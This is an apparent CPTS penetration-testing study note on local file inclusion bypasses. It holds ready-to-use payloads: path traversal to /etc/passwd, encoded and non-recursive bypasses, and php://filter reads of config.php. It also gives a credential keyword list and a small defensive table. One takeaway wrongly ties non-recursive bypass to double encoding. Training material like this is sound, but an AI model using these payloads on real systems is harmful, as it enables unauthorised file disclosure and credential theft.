```markdown
---
tags:
  - cpts
  - penetration-testing
  - lfi-bypasses-php-filters
date: "2023-10-19"
status: complete
difficulty: advanced
---

# Advanced LFI Bypasses & PHP Filters

> **🎯 Objective:** Understand and exploit advanced techniques to bypass LFI protections and use PHP filters for source code disclosure.

---

## 📋 Overview

This guide covers advanced Local File Inclusion (LFI) bypass techniques and the usage of PHP filters to read file contents, enabling source code disclosure. Key concepts include non-recursive path traversal, URL encoding, approved path bypasses, appended extension bypasses, and PHP filter chaining.

**Key Concepts:**
- Non-recursive path traversal
- URL encoding bypasses
- Approved path bypasses
- Appended extension bypasses (null byte injection)
- PHP filters for source code disclosure

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Identify vulnerable parameters and file inclusion points
curl -s "http://target.com/index.php?language=en"
```

### Service-Specific Enumeration
```bash
# Test basic LFI vulnerabilities
curl -s "http://target.com/index.php?file=../../../../etc/passwd"

# Use PHP filters to read source code
curl -s "http://target.com/index.php?file=php://filter/convert.base64-encode/resource=index.php"
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `config.php` / `database.php` | Database connection strings and credentials |
| `wp-config.php` | WordPress configuration file with database details |
| `functions.php` / `includes/config.inc.php` | Application-specific configurations |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Non-recursive path traversal filters bypassed | Full file system access | High |
| URL encoding bypasses successful | Full file system access | Medium |
| Approved path prefix used for LFI | Full file system access | Medium |
| Appended extension bypasses (null byte injection) | Full file system access | High |
| PHP filter chaining enabled | Source code disclosure | Critical |

### Misconfiguration Checklist
- [ ] Non-recursive path traversal filters not properly implemented
- [ ] URL encoding protections insufficiently robust
- [ ] Approved paths misconfigured to allow LFI
- [ ] Appended extension bypasses (null byte injection) possible
- [ ] PHP filter chaining enabled without proper validation

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Non-Recursive Path Traversal Filters Bypass
```bash
# Test non-recursive path traversal filters
http://target.com/index.php?language=....//....//....//etc/passwd
```

### Attack Vector 2: URL Encoding Bypasses
```bash
# Single and double URL encoding tests
http://target.com/index.php?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
http://target.com/index.php?language=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
```

### Attack Vector 3: Approved Path Bypasses
```bash
# Use approved path prefix then traverse out
http://target.com/index.php?language=./languages/../../../../etc/passwd
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Read sensitive files for credentials and secrets
curl -s "http://target.com/index.php?file=php://filter/convert.base64-encode/resource=config.php" | base64 -d > config.php
```

### Persistence & Lateral Movement
```bash
# Use discovered credentials to move laterally
ssh user@192.168.1.100
```

---

## 🗺️ Exam Mental Model

```text
LFI Bypass Techniques -> Non-Recursive Path Traversal -> URL Encoding -> Approved Path Prefixes -> Appended Extension Bypasses (Null Byte Injection) -> PHP Filter Chaining
```

> [!SUCCESS] LFI Rule of Thumb
> Always test for non-recursive path traversal, URL encoding bypasses, and approved path prefixes before attempting more advanced techniques.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Non-Recursive Path Traversal Filters Bypass | Monitor logs for unusual file access patterns | Implement strict input validation and filtering |
| URL Encoding Bypasses | Use WAF rules to block common encoding patterns | Harden server configurations to prevent LFI vulnerabilities |
| Approved Path Prefix Misuse | Audit approved paths regularly | Restrict path traversal using secure coding practices |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Non-recursive path traversal filters can be bypassed with double encoding.
> 2. URL encoding techniques like single and double encoding are effective against LFI protections.
> 3. Approved paths should be carefully configured to prevent misuse for LFI attacks.

---

## 🔗 Related Topics

- [[LFI-Basics]]
- [[PHP-Filters]]
- [[Source-Code-Disclosure]]

---

## 🧪 Practice

- [ ] HTB Room: File Inclusion
- [ ] CTF Challenge: PHP Filter Bypass
- [ ] Reproduce exploit manually without tools
```